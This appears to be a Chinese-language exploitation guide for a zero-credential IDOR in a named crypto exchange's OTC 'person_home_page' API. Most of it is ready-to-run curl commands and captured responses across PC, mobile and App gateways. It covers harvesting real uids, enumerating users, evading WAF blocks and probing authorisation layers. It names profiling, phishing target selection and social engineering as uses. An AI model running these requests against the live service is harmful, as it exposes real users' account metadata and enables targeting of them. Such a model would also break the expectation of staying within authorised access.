# person_home_page 零凭据读取任意用户账户元数据（IDOR；PC/移动/App 五台网关同病）

## 一句话
OTC 的 person_home_page 处理器只校验 uid、**完全未校验会话**：
无 Cookie、无 exchange-token、无请求签名，直接 POST `{"uid":<任意真实 uid>}` 即返回该用户主页与账户元数据
（含前端页面不展示的 registerTime / lastLoginTime / authLevel / mobileAuthStatus / identity 等）。
同一后端挂在 PC、移动端三网关和 App OTC 网关上，行为一致；App 网关还多回显 4 个字段。

## 前置条件
- 目标可达，无需账号
- 一个真实 uid（取自目标自身其它非预期接口的公开列表，例如
  `POST /fe-increment-api/v2/noToken/co/bonus/allRanking` → `rankList[].uid`；或 `/fe-otc-api/otc/search`；不要盲猜区间）
- 直连：`--noproxy '*'`（本机代理可能被 WAF 拦成代理页）

## 1) PC 网关基线请求（零凭据）
```bash
curl -sS --noproxy '*' -X POST 'https://www.greeng.vip/fe-otc-api/otc/person_home_page' \
  -H 'Content-Type: application/json' \
  -H 'exchange-client: pc' \
  -H 'exchange-language: zh_CN' \
  -H 'Origin: https://www.greeng.vip' \
  -H 'Referer: https://www.greeng.vip/zh_CN/' \
  --data '{"uid":33259703,"uaTime":"2026-11-10 08:05:00"}'
```
命中回显（HTTP 200，无任何会话头）：
```json
{"code":0,"msg":"成功","data":{
  "lastLoginTime":1787394272000,"mobileAuthStatus":0,"registerTime":1743765934000,
  "identity":0,"otcNickName":"<nick>","imageUrl":"","complainNum":0,
  "loginStatus":0,"completeOrders":0,"authLevel":1,"sucComplainNum":0}}
```

## 2) 换 uid 证明是真实用户记录（不是固定模板）
```bash
curl -sS --noproxy '*' -X POST 'https://www.greeng.vip/fe-otc-api/otc/person_home_page' \
  -H 'Content-Type: application/json' \
  --data '{"uid":34296130,"uaTime":"2026-11-10 08:20:00"}'
# → {"code":0,"data":{"otcNickName":"Green-X_34296130",
#    "registerTime":1758596530000,"lastLoginTime":1765954838000,...}}
```
昵称、注册时间、最后登录时间随 uid 改变 → 按 uid 查库，可对任意用户重复（CWE-639）。

## 3) 阴性对照（必做）
```bash
curl -sS --noproxy '*' -X POST 'https://www.greeng.vip/fe-otc-api/otc/person_home_page' \
  -H 'Content-Type: application/json' \
  --data '{"uid":99999999999,"uaTime":"2026-11-10 08:20:00"}'
# → {"code":"10001","msg":"网络异常","message":null,"data":null}
```
真实 uid=code 0 + 不存在 uid=10001 的分叉，排除固定模板/缓存伪造 200。

## 4) 同族接口（鉴权缺口成立、数据可能为空）
```bash
curl -sS --noproxy '*' -X POST 'https://www.greeng.vip/fe-otc-api/otc/v4/person_ads' \
  -H 'Content-Type: application/json' \
  --data '{"uid":33259703,"page":1,"pageSize":10,"adType":"BUY","closeHide":"1","uaTime":"2026-11-10 08:21:00"}'
# → {"code":0,"msg":"成功","data":{"count":0,"adList":[]}}
```
返回 code=0 而不是未登录码（10002）→ 未校验登录；但该用户当前无广告，adList 为空，
只能证明访问控制缺口，不能证明取到广告数据。

## 5) 多主机扩散：PC / 移动三网关（同一 /fe-otc-api 前缀）
| 主机 | 结果 |
|---|---|
| www.greeng.vip | 200 `code:0`（主验证） |
| m.greeng.vip | 200 `code:0`，data 与 www 逐字段相同（254B body） |
| mco.greeng.vip | 200 `code:0`，同上 |
| motc.greeng.vip | 200 `code:0`，同上 |

```bash
for H in m.greeng.vip mco.greeng.vip motc.greeng.vip; do
  curl -sS --noproxy '*' -X POST "https://$H/fe-otc-api/otc/person_home_page" \
    -H 'Content-Type: application/json' -H 'exchange-client: pc' \
    --data '{"uid":33259703,"uaTime":"2026-11-10 12:00:00"}'; echo
done
```
命中后用 python 逐字段比对三台与 www 的 `data` 是否 identical —— 一致即说明同一后端、同一缺口。

## 6) App OTC 网关变体（2026-11-10 task#199 新增，路径不同、字段更多）
App 端 OTC 网关把服务直接挂在**根路径**，没有 `/fe-otc-api` 前缀，鉴权同样缺失，
而且**连 `exchange-client` 头都不需要**，只要 `Content-Type: application/json`：

```bash
curl -sS --noproxy '*' -X POST 'https://otcappapi.greeng.vip/otc/person_home_page' \
  -H 'Content-Type: application/json' \
  --data '{"uid":33259703,"uaTime":"2026-11-10 15:00:00"}'
```
→ 200（346B）
```json
{"code":0,"msg":"成功","data":{
  "mobileAuthStatus":0,"superCompanyStatus":0,"registerTime":1743765934000,
  "otcNickName":"<nick>","otcOrderAvePaidTime":0.0,"complainNum":0,"loginStatus":0,
  "emailBindingStatus":1,"sucComplainNum":0,"lastLoginTime":1787394272000,
  "trustScore":0.0000,"identity":0,"imageUrl":"","completeOrders":0,"authLevel":1}}
```
相比 PC/移动网关，App 网关**额外回显 4 个字段**：`emailBindingStatus`、`trustScore`、
`otcOrderAvePaidTime`、`superCompanyStatus` —— 可用于判断邮箱绑定状态与风控评分/平均放币时长。
换 uid=34296130 → 200（350B），昵称/注册/登录时间随之变化。

### App 网关的缺陷层级探针
```bash
# ① 同主机其它处理器确实做登录校验 → 证明不是"本次带着会话"
curl -sS --noproxy '*' -X POST 'https://otcappapi.greeng.vip/otc/payment/find' \
  -H 'Content-Type: application/json' --data '{}'
# → 200 {"code":10002,"msg":"未登录","data":null}

# ② 不存在路径直达框架 404 → 证明没有全局登录过滤器
curl -sS --noproxy '*' 'https://otcappapi.greeng.vip/otc/__zz_not_exist_<rand>'
# → 404 {"timestamp":...,"status":404,"error":"Not Found","message":"No message available","path":"/otc/__zz_not_exist_<rand>"}
```
两条同时成立 = 处理器级鉴权缺失（Spring 应用，无全局过滤器，别的处理器自己校验了）。

## 7) PC/移动网关的缺陷层级探针（关键，别只凭 code=0 下结论）
```bash
# 无全局过滤器 → 404 且 body 回显该路径
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' -X POST \
  "https://m.greeng.vip/fe-ex-api/__zz_authprobe_<rand>" \
  -H 'Content-Type: application/json' --data '{}'

# 有鉴权体系且本次确实无会话 → 10002
curl -sS --noproxy '*' -X POST "https://m.greeng.vip/fe-ex-api/common/user_info" \
  -H 'Content-Type: application/json' --data '{"uaTime":"2026-11-10 12:00:00"}'
# → {"code":"10002","msg":"用户未登录","message":null,"data":null}
```
实测：`/fe-ex-api/__zz_authprobe` 返回 404（body 回显 path）→ 该网关没有全局登录过滤器，
person_home_page 的 code=0 是处理器自己漏校验；`fe-ex-api/common/user_info → 10002`
同时证明「本次请求确实没带会话」+「鉴权体系存在」。两个探针缺一不可。

## 判据汇总
| 输入 | 回显 | 结论 |
|---|---|---|
| 真实 uid + 无会话头 | `code:0` + 昵称/时间戳 | 非预期读取成立 |
| 不同真实 uid | 昵称/时间戳随之变化 | 真实库记录，可枚举 |
| 不存在 uid | `10001 网络异常` | 阴性对照，排除模板 |
| 同前缀 v4/person_ads | `code:0`（非 10002） | 同类缺登录校验 |
| m/mco/motc 同请求 | `code:0`，data 与 www identical | 缺口扩散到移动网关 |
| App 网关根路径 | `code:0` + emailBindingStatus/trustScore | 缺口扩散到 App 网关，多 4 字段 |
| 不存在路径探针 | 404 + path 回显 | 该网关无全局登录过滤器 |
| payment/find 或 common/user_info | `10002 未登录` | 请求确无会话，鉴权体系存在 |

## 失败排查
1. 缺 `Content-Type: application/json`（PC/移动网关还缺 `exchange-client`）→ 网关直接拒绝。
2. uid 用了不存在值 → 10001，被误判为接口不可用；先拿真实 uid。
3. 本地代理/代理池被 WAF 拦 → `--noproxy '*'` 或换直连出口；移动/App 网关可 `--resolve` 固定源站 IP。
4. 只测一个 uid / 只测一台主机就定论 → 必须「真实 uid 变化 + 不存在 uid 10001」双向对照，多主机做 data 逐字段比对。
5. 把 10001 当成「接口不存在」→ 换一个已知真实 uid 再试，仍 10001 才是接口口径变了。
6. App 网关路径写成 `/fe-otc-api/otc/...` → 404；它是根路径 `/otc/...`。反过来 PC 网关不带前缀也是 404。

## 影响边界
- 泄露：OTC 昵称、注册时间、最后登录时间、authLevel、手机/邮箱认证状态、identity、成交/投诉计数、
  trustScore、平均放币时长、superCompanyStatus 等账户元数据。
- 用途：用户画像、活跃度筛选、凭据复用验证/钓鱼目标挑选、社工（部分字段前端不展示）。
- 不直接泄露：余额、资金流水、完整手机号。